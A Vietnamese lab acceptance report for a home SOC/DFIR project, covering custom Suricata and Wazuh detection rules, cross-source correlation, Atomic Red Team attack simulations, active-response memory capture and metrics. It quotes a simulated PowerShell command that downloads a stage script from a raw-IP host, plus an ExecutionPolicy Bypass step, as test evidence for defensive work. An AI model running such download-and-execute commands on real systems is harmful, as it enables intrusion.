# Báo cáo Nghiệm thu Mốc 5 (Milestone 5): Custom Ruleset, Cross-Correlation & Kiểm thử Định lượng

## 1. Thông tin Chung, Phạm vi Ruleset & Cửa sổ Thời gian Thực nghiệm

- **Phạm vi nghiệm thu:** Triển khai và kiểm chứng bộ luật phát hiện đa tầng **Suricata 8.0.8** (`8` custom behavioral rules `SID 9000001–9000008`), **Wazuh 4.14** (`16` rules chia 3 tầng gồm Host Sysmon `100100–100103`, Chuẩn hóa/Lọc nhiễu NIDS `100201–100209`/`100219`, và Tương quan đa nguồn `<global_frequency />` `100300–100301`), cấu hình Active Response `<rules_id>100100,100300</rules_id>`, bộ 4 luật YARA ([rules.yar](../dfir-server/yara-rules/rules.yar)), cùng 6 kịch bản tấn công chuẩn hóa + 1 kịch bản lưu lượng nền hợp lệ (Benign Baseline).
- **Cấu hình tài nguyên 3 máy ảo khi thực nghiệm Mốc 5:** Nhằm giải phóng RAM cho máy Host Windows mà vẫn duy trì đầy đủ 5 dịch vụ SOC/DFIR hoạt động liên tục:
  - `pfSense-FW`: `1.5 GB RAM`, chạy chế độ **Headless Start** (`Start without GUI`).
  - `Ubuntu-Wazuh-SOC`: hạ từ `6 GB` xuống **`5 GB RAM`** (cộng thêm `2.0 GiB` `/swapfile` và `detect.profile: low` từ Mốc 4), chạy chế độ **Headless Start**.
  - `WIN10-VICTIM`: hạ từ `6 GB` xuống **`4 GB RAM`**, cài đặt bộ kiểm thử **Atomic Red Team** tại `C:\AtomicRedTeam`.
- **Trạng thái nghiệm thu:** Đạt toàn bộ **6/6** tiêu chí nghiệm thu thực tế (`100%` Detection Rate trên 6 kịch bản tấn công, `0%` NIDS False Positive Rate, `0%` False Containment Rate, giảm `24.4%` cảnh báo NIDS trùng lặp qua `100219`, và `2/2` phiên Active Response hoàn tất với `SHA-256 VERIFIED`).

### 1.1. Phân tách Cửa sổ Thời gian Thực nghiệm (UTC)

Toàn bộ phiên thu thập bằng chứng diễn ra liên tục từ `2026-12-13T09:39:35Z` đến `2026-12-13T10:28:54Z` (`49 phút 19 giây`), được phân tách thành 3 pha rạch ròi theo dấu thời gian trong [resources_m5.txt](../m5_evidence/resources_m5.txt):

| Pha | Khung giờ (UTC) | Thời lượng | Suricata Alerts (`eve_m5`) | Wazuh Alerts (`wazuh_m5`) | Ghi chú chính |
| :--- | :---: | :---: | :---: | :---: | :--- |
| **Pha 0: Cài đặt Atomic Red Team** | `09:39:35` – `09:44:30` | `~5 phút` | `1` (`9000003`) | `235` (`92203`: 211, `92213`: 19, `92201`: 2...) | Nhiễu cài đặt khi `Install-AtomicRedTeam` tải gói GitHub/NuGet |
| **Pha 1: 6 Kịch bản Tấn công** | `09:47:59` – `10:15:45` | `~28 phút` | `40` (`25` Custom, `15` ET Open) | `95` (gồm `100100`, `100300`) | Đủ 6 kịch bản phát hiện đúng; kích hoạt fix `<global_frequency />` lúc `10:09:57Z` |
| **Pha 2: Lưu lượng nền hợp lệ (Benign Baseline)** | `10:15:45` – `10:28:54` | `13 phút 09s` (`10` vòng) | **`0`** | `16` (`10`x `100101` lvl 7; `6` log `sudo` agent `000`) | **`0` cảnh báo NIDS, `0` tương quan, `0` cô lập nhầm** |
| **Tổng cộng** | `09:39:35` – `10:28:54` | `49 phút 19s` | **`41`** (`26` Custom, `15` ET Open) | **`346`** | `0` dòng JSON lỗi cú pháp ở cả 2 tệp |

---

## 2. Bảng Đối chiếu 6 Tiêu chí Nghiệm thu Mốc 5

| STT | Tiêu chí Nghiệm thu | Kết quả | Bằng chứng Đối chiếu (`m5_evidence/` & Repo) |
| :---: | :--- | :--- | :--- |
| 1 | Bộ `8` luật hành vi Suricata (`SID 9000001–9000008`) vượt qua `sudo suricata -T`, bắt gói trên `enp0s8` và ghi đầy đủ vào `eve.json` | **Đạt** (`26/26` custom alerts khớp) | [suricata-rules/local.rules](../suricata-rules/local.rules), [eve_m5.jsonl](../m5_evidence/eve_m5.jsonl) |
| 2 | Bộ `16` luật Wazuh 3 tầng vượt qua `sudo /var/ossec/bin/wazuh-analysisd -t`, chuẩn hóa NIDS (`100201–100209`) và triệt nhiễu `100219` (`level 0`) | **Đạt** (`26/26` NIDS chuẩn hóa; `10/10` ET INFO bị triệt) | [local_rules.xml](../wazuh-configs/rules/local_rules.xml), [wazuh_m5.jsonl](../m5_evidence/wazuh_m5.jsonl) |
| 3 | Tỷ lệ phát hiện (Detection Rate) đạt `100%` trên 6 kịch bản tấn công chuẩn hóa (`KB 1–6`) và hoàn tất kiểm chứng `8/8` SID Suricata qua M4–M5 | **Đạt** (`6/6 = 100%`) | [milestone5_atomic_test_plan.md](milestone5_atomic_test_plan.md), [eval_m5_metrics.py](scripts/eval_m5_metrics.py) |
| 4 | Luật tương quan đa nguồn `100300` (`level 12`, `<global_frequency />`) kết nối Network + Host và kích hoạt trọn vẹn Active Response -> DFIR Server | **Đạt** (`2/2` case `SHA-256 VERIFIED`, Telegram `sent`, YARA matched) | [custody 095329](../m5_evidence/custody_Case_WIN10-VICTIM_20261213_095329_2417fd.json), [custody 101120](../m5_evidence/custody_Case_WIN10-VICTIM_20261213_101120_e6fef0.json) |
| 5 | Lưu lượng nền hợp lệ (Benign Baseline `10` vòng) đạt `0%` NIDS FPR, `0%` cô lập nhầm và `100%` Containment Precision | **Đạt** (`0` NIDS alerts, `0` AR triggers, `2/2` Precision) | [wazuh_m5.jsonl](../m5_evidence/wazuh_m5.jsonl), [resources_m5.txt](../m5_evidence/resources_m5.txt) |
| 6 | Hạ tầng 3 VM chạy ổn định ở mức RAM cắt giảm (`5 GB` Ubuntu, `4 GB` Win10, `1.5 GB` pfSense), đủ `5/5` dịch vụ `active` | **Đạt** (`3.0/4.8 GiB` RAM, `256 KiB` Swap, Suricata peak `552.0 MiB`) | [resources_m5.txt](../m5_evidence/resources_m5.txt) |

---

## 3. Kết quả Kiểm thử 6 Kịch bản Tấn công & Phân bố Cảnh báo

### 3.1. Bảng Tổng hợp 6 Kịch bản Tấn công (Detection Rate = `6/6` = `100%`)

| Kịch bản | MITRE ATT&CK | Thời điểm (UTC) | Suricata SID khớp | Wazuh Rule khớp (Level) | Active Response | Kết quả |
| :--- | :---: | :---: | :--- | :--- | :---: | :---: |
| **KB 1: Hồi quy PowerShell Encoded** | `T1059.001` | `09:53:04` | — (Host-only) | `100100` (`lvl 12`, PID `5316`) | Có (đúng kỳ vọng) | **Đạt** |
| **KB 2: Cross-Correlation Network + Host** | `T1105`, `T1059.001` | `10:10:57` | `9000002`, `9000004`, `9000006` | `100201` (`6`), `100204` (`7`), `100202` (`8`) -> **`100300` (`lvl 12`, PID `1364`)** | Có (đúng kỳ vọng) | **Đạt** |
| **KB 3: TCP SYN Scan & SMB 445 Sweep** | `T1046`, `T1021.002` | `09:50:08`–`09:50:55` | `9000003` (4), `9000007` (4) | `100203` (`8`), `100207` (`8`) | Không (`0` cô lập nhầm) | **Đạt** |
| **KB 4: DNS Tunneling (Subdomain dài)** | `T1071.004` | `09:50:49`–`09:50:51` | `9000005` (1) | `100206` (`7`), `100102` (`7`, PID `872`) | Không (`0` cô lập nhầm) | **Đạt** |
| **KB 5: TLS trên Cổng phi tiêu chuẩn `4443`** | `T1573.002` | `09:51:18`–`09:51:19` | `9000008` (1, `app_proto: tls`) | `100208` (`7`), `100101` (`7`, PID `400`) | Không (`0` cô lập nhầm) | **Đạt** |
| **KB 6: Atomic Red Team Registry Run Key** | `T1547.001` | `09:47:59`–`09:48:04` | — (Host-only) | `100103` (`8`, PID `9364` & `4212`), `92302` (`6`), `92041` (`10`) | Không (`0` cô lập nhầm) | **Đạt** |

*(Ghi chú: `SID 9000001` / Wazuh Rule `100209` đã được kiểm chứng thực tế tại Mốc 4 với `httpbin.org/get?res=uid=0(root)`; cộng dồn M4–M5 đã xác thực trọn vẹn `8/8` luật Suricata tự viết.)*

### 3.2. Phân bố Cảnh báo Suricata theo SID (`eve_m5.jsonl`)

| SID | Phân loại | Số lượng | Signature |
| :--- | :---: | :---: | :--- |
| `9000002` | AutoDFIR Custom | `5` | `AutoDFIR NIDS: PowerShell HTTP User-Agent Outbound Request` |
| `9000003` | AutoDFIR Custom | `5` | `AutoDFIR NIDS: Potential Internal TCP SYN Port Scan` |
| `9000004` | AutoDFIR Custom | `5` | `AutoDFIR NIDS: Suspicious Script or Binary Download via CLI Tool` |
| `9000006` | AutoDFIR Custom | `5` | `AutoDFIR NIDS: Outbound HTTP Request to Raw IPv4 Host` |
| `9000007` | AutoDFIR Custom | `4` | `AutoDFIR NIDS: Suspicious SMB Port 445 Sweep or Lateral Movement Probe` |
| `9000005` | AutoDFIR Custom | `1` | `AutoDFIR NIDS: Potential DNS Tunneling via Long Encoded Subdomain` |
| `9000008` | AutoDFIR Custom | `1` | `AutoDFIR NIDS: Outbound TLS Session on Non-Standard Port` |
| `2032162` | ET Open | `5` | `ET INFO PS1 Powershell File Request` |
| `2033355` | ET Open | `5` | `ET INFO Windows Powershell User-Agent Usage` |
| `2071744` | ET Open | `5` | `ET INFO Observed WindowsPowerShell/5.1 User Agent Usage` |
| **Tổng** | — | **`41`** | **`26` Custom (`63.4%`) + `15` ET Open (`36.6%`)** |

### 3.3. Phân bố Cảnh báo Wazuh Custom (`100xxx`) theo Pha Thời gian (`wazuh_m5.jsonl`)

| Rule ID | Tầng | Level | Pha Attack (`< 10:15:45Z`) | Pha Benign (`>= 10:15:45Z`) | Tổng | Vai trò trong Kiến trúc |
| :--- | :---: | :---: | :---: | :---: | :---: | :--- |
| `100100` | Layer 1 (Host) | `12` | `1` | `0` | `1` | Kích hoạt AR trực tiếp với PowerShell mã hóa (`PID 5316`) |
| `100101` | Layer 1 (Host) | `7` | `1` | `10` | `11` | Tín hiệu Host trung gian LOLBin tải/truyền mạng (`curl.exe`, ...) |
| `100102` | Layer 1 (Host) | `7` | `2` | `0` | `2` | Tín hiệu Host trung gian kết nối mạng ra ngoài từ tiến trình kịch bản |
| `100103` | Layer 1 (Host) | `8` | `4` | `0` | `4` | Tín hiệu Host ghi khóa khởi động Registry Run (`T1547.001`) |
| `100201` | Layer 2 (NIDS) | `6` | `5` | `0` | `5` | Chuẩn hóa Suricata `9000002` (`T1059.001`) |
| `100202` | Layer 2 (NIDS) | `8` | `5` | `0` | `5` | Chuẩn hóa Suricata `9000004` (`T1105`) |
| `100203` | Layer 2 (NIDS) | `8` | `5` | `0` | `5` | Chuẩn hóa Suricata `9000003` (`T1046`) |
| `100204` | Layer 2 (NIDS) | `7` | `5` | `0` | `5` | Chuẩn hóa Suricata `9000006` (`T1071.001`) |
| `100206` | Layer 2 (NIDS) | `7` | `1` | `0` | `1` | Chuẩn hóa Suricata `9000005` (`T1071.004`) |
| `100207` | Layer 2 (NIDS) | `8` | `4` | `0` | `4` | Chuẩn hóa Suricata `9000007` (`T1021.002`) |
| `100208` | Layer 2 (NIDS) | `7` | `1` | `0` | `1` | Chuẩn hóa Suricata `9000008` (`T1573.002`) |
| `100219` | Layer 2 (Filter) | `0` | `(10 bị triệt)` | `0` | `0` ghi file | Triệt tiêu `2033355` (`5`) và `2071744` (`5`) trước khi ghi `alerts.json` |
| `100300` | Layer 3 (Corr) | `12` | `1` | `0` | `1` | Kích hoạt AR tương quan chéo Host + NIDS (`PID 1364`) |

---

## 4. Đánh giá Lọc nhiễu (`100219`), Tương quan Đa nguồn (`100300`) & Benign Baseline

- **Chuẩn hóa Layer 2 (`100201–100208`):** Toàn bộ **`26/26` (`100%`)** cảnh báo Suricata custom trong `eve_m5.jsonl` được Wazuh tiếp nhận, gắn MITRE ATT&CK ID và phân nhóm `autodfir_nids`.
- **Triệt tiêu nhiễu qua `100219` (`level 0`):** Suricata `eve_m5.jsonl` phát sinh `5`x `SID 2033355` + `5`x `SID 2071744` = **`10` cảnh báo ET INFO trùng lặp**, và **`0/10`** lọt vào `wazuh_m5.jsonl`. Hiệu quả giảm tải đạt **`24.4%`** trên tổng cảnh báo NIDS (`10/41`) và **`66.7%`** trên cảnh báo ET Open (`10/15`). *(Lưu ý kỹ thuật: Wazuh không ghi rule `level="0"` xuống `alerts.json`, nên mức độ triệt nhiễu phải tính bằng hiệu số giữa `eve_m5.jsonl` và `wazuh_m5.jsonl`.)*
- **Chứng minh giá trị kiến trúc 3 tầng trong Benign Baseline (`10` vòng, `13 phút 09 giây`):**
  - **NIDS False Positive Rate:** **`0%`** (`0` cảnh báo trên `40` truy vấn DNS + `10` HTTP request `curl.exe` + nền Windows).
  - **False Containment Rate (Tỷ lệ cô lập nhầm):** **`0%`** (`0` lần kích hoạt Active Response).
  - **Layer 1 Host (`100101`, `level 7`):** Ghi nhận `10` cảnh báo trung gian trên lệnh hợp lệ `"C:\Windows\system32\curl.exe" -s -o NUL http://example.com`. Nếu gán trực tiếp Active Response ở tầng đơn lẻ này sẽ gây **`10/10` lần cô lập nhầm**. Nhờ điều kiện hội tụ với tín hiệu mạng `autodfir_nids` trong cửa sổ `60 giây` của `100300`, hệ thống duy trì **Containment Precision = `2/2` = `100%`** (`17` cảnh báo Host trung gian + `26` cảnh báo NIDS nhưng chỉ cô lập đúng `2` tiến trình mục tiêu `5316` và `1364`).

---

## 5. Độ trễ Đường ống, Phân rã MTTR & Chain of Custody

- **Độ trễ NIDS -> SIEM (`Suricata -> Wazuh`, `31` mẫu trên cùng đồng hồ Ubuntu):** `Min = 21 ms` | `Avg = 625 ms` | `Max = 1,659 ms`.
- **Xử lý sai lệch đồng hồ (Clock Skew):** Đối chiếu các dấu thời gian `win.system.systemTime` (Win10 UTC) và `timestamp` (Ubuntu UTC) cho thấy đồng hồ `WIN10-VICTIM` trễ hơn `Ubuntu-Wazuh-SOC` khoảng `~3.4 giây`. Để loại trừ hoàn toàn sai lệch đồng hồ giữa 2 máy ảo, các mốc bên dưới được đo trên **cùng đồng hồ nội bộ của từng VM**:
  - **MTTD + AR Dispatch (`Win10 clock`):** Từ `Sysmon Event ID 1` của tiến trình tấn công đến `Sysmon Event ID 1` của wrapper `dfir-triage.cmd` (Rule `92052`).
  - **Hoàn tất Rule `netsh` Allow (`Win10 clock`):** Từ `Sysmon Event ID 1` tiến trình tấn công đến lệnh `netsh.exe advfirewall firewall add rule ...` cuối cùng (Rule `92043`, cổng `8000`) — ngay trước 2 lệnh bật policy `blockinbound,blockoutbound`.
  - **Tổng thời gian Alert -> Custody + YARA + Telegram (`Ubuntu clock`):** Từ `timestamp` cảnh báo kích hoạt (`100100`/`100300`) trên Wazuh Manager đến `received_utc` tại DFIR Receiver sau khi đã giải nén, kiểm định `SHA-256`, quét YARA và gửi Telegram.

| Phiên | Rule kích hoạt | PID | MTTD + AR Dispatch (`Win10`) | `netsh` Allow Xong (`Win10`) | Alert -> Custody + YARA + Telegram (`Ubuntu`) | Dung lượng DMP / ZIP (Files) | SHA-256 & Telegram |
| :--- | :---: | :---: | :---: | :---: | :---: | :---: | :---: |
| **Case 1** (`095329_2417fd`) | `100100` (Direct) | `5316` | **`1.08 s`** | **`2.49 s`** *(cô lập hoàn tất `<= 2.76 s`)* | **`24.86 s`** | `221.28 MiB` / `78.80 MiB` (`29`) | `VERIFIED` / `sent` |
| **Case 2** (`101120_e6fef0`) | `100300` (Cross-Corr) | `1364` | **`1.02 s`** | **`1.88 s`** *(cô lập hoàn tất `<= 2.22 s`)* | **`22.80 s`** | `227.74 MiB` / `81.46 MiB` (`29`) | `VERIFIED` / `sent` |
| **Trung bình** | — | — | **`1.05 s`** | **`~2.5 s`** | **`23.83 s`** | `224.51 MiB` / `80.13 MiB` | **`2/2` (`100%`)** |

- **Chain of Custody (SHA-256):**
  - Case 1 (`Case_WIN10-VICTIM_20261213_095329_2417fd`, PID `5316`): `client_sha256 == server_sha256 = b7800f9886bfd783672c0ac24ad93b2bb4bbea9dddb666021852b72c6f0b7471` (`VERIFIED`), YARA `proc_5316.dmp`: `[AutoDFIR_PowerShell_Obfuscation_Memory, AutoDFIR_Smoke_Test_Marker]`.
  - Case 2 (`Case_WIN10-VICTIM_20261213_101120_e6fef0`, PID `1364`): `client_sha256 == server_sha256 = 16cf554b9585adf2c29b3fe54803264f327f5f6601eb52244ac3af0a04cd9c30` (`VERIFIED`), YARA `proc_1364.dmp`: `[AutoDFIR_PowerShell_Obfuscation_Memory, AutoDFIR_Smoke_Test_Marker]`; `alert.json` & `triage_summary.txt`: `[AutoDFIR_Smoke_Test_Marker]`.

### 5.1. Trích đoạn Bằng chứng Tương quan `100300` & Custody Metadata

- **Alert `100300` trên Wazuh ([wazuh_m5.jsonl](../m5_evidence/wazuh_m5.jsonl)):**

```json
{
  "timestamp": "2026-12-13T10:10:57.704+0000",
  "rule": {
    "id": "100300",
    "level": 12,
    "frequency": 2,
    "description": "AutoDFIR Cross-Correlation: Suspicious host activity (C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe, PID: 1364) correlated with Suricata NIDS alert on WIN10-VICTIM",
    "mitre": {
      "id": ["T1105", "T1059.001"],
      "tactic": ["Command and Control", "Execution"]
    },
    "groups": ["autodfir", "correlation", "autodfir_ar_trigger"]
  },
  "agent": { "id": "001", "name": "WIN10-VICTIM", "ip": "192.168.10.10" },
  "data": {
    "win": {
      "system": { "eventID": "1", "systemTime": "2026-12-13T10:10:53.7805031Z" },
      "eventdata": {
        "processId": "1364",
        "image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe",
        "commandLine": "\"C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe\" -NoProfile -Command \"$r = Invoke-WebRequest -Uri \\\"http://10.0.2.2:8080/stage.ps1\\\" -UseBasicParsing; $AutoDfirMarker = \\\"AUTODFIR_SMOKE_TEST_MARKER_2026\\\"; $s = \\\"Start-BitsTransfer CurrentVersion\\\\Run\\\"; Write-Output \\\"Correlated PID: $PID\\\"; Start-Sleep -Seconds 35\""
      }
    }
  }
}
```

- **Custody Metadata của Case 2 ([custody_Case_WIN10-VICTIM_20261213_101120_e6fef0.json](../m5_evidence/custody_Case_WIN10-VICTIM_20261213_101120_e6fef0.json)):**

```json
{
  "case_id": "Case_WIN10-VICTIM_20261213_101120_e6fef0",
  "received_utc": "2026-12-13T10:11:20.501765+00:00",
  "hostname": "WIN10-VICTIM",
  "rule_id": "100300",
  "target_pid": "1364",
  "archive_size_bytes": 85419716,
  "integrity_status": "VERIFIED",
  "extracted_file_count": 29,
  "telegram_status": "sent"
}
```

---

## 6. Hiệu năng Tài nguyên Hạ tầng sau Cắt giảm RAM (`resources_m5.txt`)

Số liệu đo sau `56 phút` vận hành liên tục trọn vẹn 3 pha thực nghiệm trên cấu hình `5 GB` RAM cho `Ubuntu-Wazuh-SOC`:

| Thành phần (`Ubuntu-Wazuh-SOC`) | Giá trị Thực đo | Ngưỡng An toàn / Đánh giá |
| :--- | :--- | :--- |
| **Bộ nhớ vật lý (RAM)** | `3.0 GiB used` / `4.8 GiB total` (`1.8 GiB available`) | Còn dư `37.5%` RAM khả dụng; không bị OOM-Killer |
| **Swap (`/swapfile`)** | `256 KiB used` / `2.0 GiB total` | Gần như không phải hoán trang ra đĩa |
| **Suricata `8.0.8` (`detect.profile: low`)** | `551.8 MiB` (đỉnh `552.0 MiB`), `9` tasks, `56 phút` uptime | Ổn định với `53.700+` rules trên giao diện `enp0s8` |
| **Ổ đĩa `/dev/sda2`** | `27 GB used` / `59 GB total` (`47%`, trống `30 GB`) | Đủ dư lưu nhiều gói memory dump `.dmp` và `.zip` |
| **Trạng thái 5 dịch vụ** | `wazuh-indexer`, `wazuh-manager`, `suricata`, `dfir-receiver`, `span-nic-setup` | `5/5` đều ở trạng thái `active` |

---

## 7. Sự cố Thực tế, Khắc phục & Đánh giá Hạn chế / Cải tiến

### 7.1. Sự cố Kỹ thuật Đã Xử lý trong Mốc 5

| STT | Hiện tượng Gặp phải | Nguyên nhân Gốc | Cách Khắc phục & Kết quả |
| :---: | :--- | :--- | :--- |
| 1 | `wazuh-analysisd -t` báo `ERROR (5107)` tại rule `100219` và luật `1002xx` không khớp field | Biểu thức `(...)` thiếu `type="pcre2"` (osregex từ chối) và decoder JSON của Wazuh lưu `alert.signature_id` không có tiền tố `data.` | Xóa tiền tố `data.` trên toàn bộ `100201–100219` & `100301`, bổ sung `type="pcre2"`; nạp thành công `8523` rules |
| 2 | `wazuh-manager.service` báo `Result: timeout` khi khởi động lại ở mức `5 GB RAM` | Khi boot nguội, `wazuh-indexer`, `suricata` nạp 53k rules và `wazuh-analysisd` tranh CPU vượt ngưỡng mặc định `90s` của systemd | Tạo `/etc/systemd/system/wazuh-manager.service.d/override.conf` với `TimeoutStartSec=300`; cả 5 service đều `active` |
| 3 | PowerShell chặn chạy `install-art.ps1` trên `WIN10-VICTIM` | Chính sách ExecutionPolicy mặc định của Windows không cho chạy script tải về | Đặt `Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass -Force` chỉ trong phiên cài đặt |
| 4 | Test 2.2 ban đầu không nổ `100300` dù `100201`/`100202`/`100204` và `100103` nổ cách nhau `1s` | Từ Wazuh 3.11+ (PR `#3931`), `if_matched_group` mặc định chỉ khớp trong **cùng `agent.id`**, trong khi Suricata thuộc `agent 000` còn Sysmon thuộc `agent 001` | Thêm `<global_frequency />` vào `100300` và `100301`; chạy lại Test 2.2 -> `100300` kích hoạt đúng trên `PID 1364` |
| 5 | `jq` báo lỗi ở dòng `670` của `/var/log/suricata/eve.json` khi trích xuất | Tồn tại 1 bản ghi dở dang/lỗi cú pháp trong tệp log đang ghi | Lọc bằng `jq -R -c 'fromjson? \| select(type=="object" ...)'`; thu được `41/41` alerts (`0` bad lines) |

### 7.2. Bốn Phát hiện & Đề xuất Cải tiến cho Mốc 6 / Giai đoạn 2

1. **Đối chiếu YARA trên Case 2 (`proc_1364.dmp` & `alert.json`):** Trong `alert.json` của Case 2 chứa đủ 3 chuỗi `Invoke-WebRequest`, `Start-BitsTransfer`, `CurrentVersion\Run`, nhưng kết quả trả về chỉ có `AutoDFIR_Smoke_Test_Marker` (trên `alert.json`) và `AutoDFIR_PowerShell_Obfuscation_Memory` + `AutoDFIR_Smoke_Test_Marker` (trên `proc_1364.dmp`). Điều này cho thấy tệp `/opt/dfir-server/yara-rules/rules.yar` trên Ubuntu nhiều khả năng vẫn là bản 2 luật của Mốc 3 chưa đồng bộ bản 4 luật mới nhất trong repo; đồng thời `AutoDFIR_PowerShell_Obfuscation_Memory` vẫn khớp `proc_1364.dmp` do tiến trình `powershell.exe` tự nạp `System.Management.Automation.dll` chứa sẵn các chuỗi CLR (`Invoke-Expression`, `AmsiUtils`, `Reflection.Assembly`).
2. **Tinh chỉnh Rule `100101` ([local_rules.xml](../wazuh-configs/rules/local_rules.xml)):** Rule hiện tại bắt mọi lệnh `curl.exe http://...`, làm phát sinh `10` cảnh báo `level 7` trong Benign Baseline. Có thể thu hẹp để chỉ bắt `curl.exe`/`iwr` khi tải đuôi file thực thi/kịch bản hoặc kết nối tới IP trần, giúp giảm thêm cảnh báo tầng Host trung gian.
3. **Tinh chỉnh `SID 9000003` ([local.rules](../suricata-rules/local.rules)):** Vì đặt đích `any any`, luật quét SYN kích hoạt `1` lần trong Pha 0 khi `Install-AtomicRedTeam` mở nhiều luồng HTTPS tới GitHub (`57.155.142.104:443`). Nên giới hạn đích thành `$HOME_NET any` hoặc loại trừ cổng `80,443` trong các bản tối ưu tiếp theo.
4. **Dữ liệu chi tiết còn thiếu trong gói bằng chứng Mốc 5:** Trường `tls.ja3`/`tls.ja4` của `SID 9000008` được Suricata ghi ở bản ghi `event_type: "tls"` (cùng `flow_id: 1741057216250921`) nên bị bộ lọc `grep '"event_type":"alert"'` loại khi gom `eve_m5.jsonl`; ngoài ra tệp `C:\DFIR_Staging\triage_execution.log` chưa được kéo về từ `WIN10-VICTIM` nên báo cáo dùng dấu thời gian Sysmon (`92052`/`92043`) và `custody_*.json` để đo `MTTD + Dispatch`, `netsh` Allow và tổng `Alert -> Custody`, chưa tách riêng từng giây cho 3 bước nội bộ `ProcDump`, `Compress-Archive` và `HTTP Upload`.
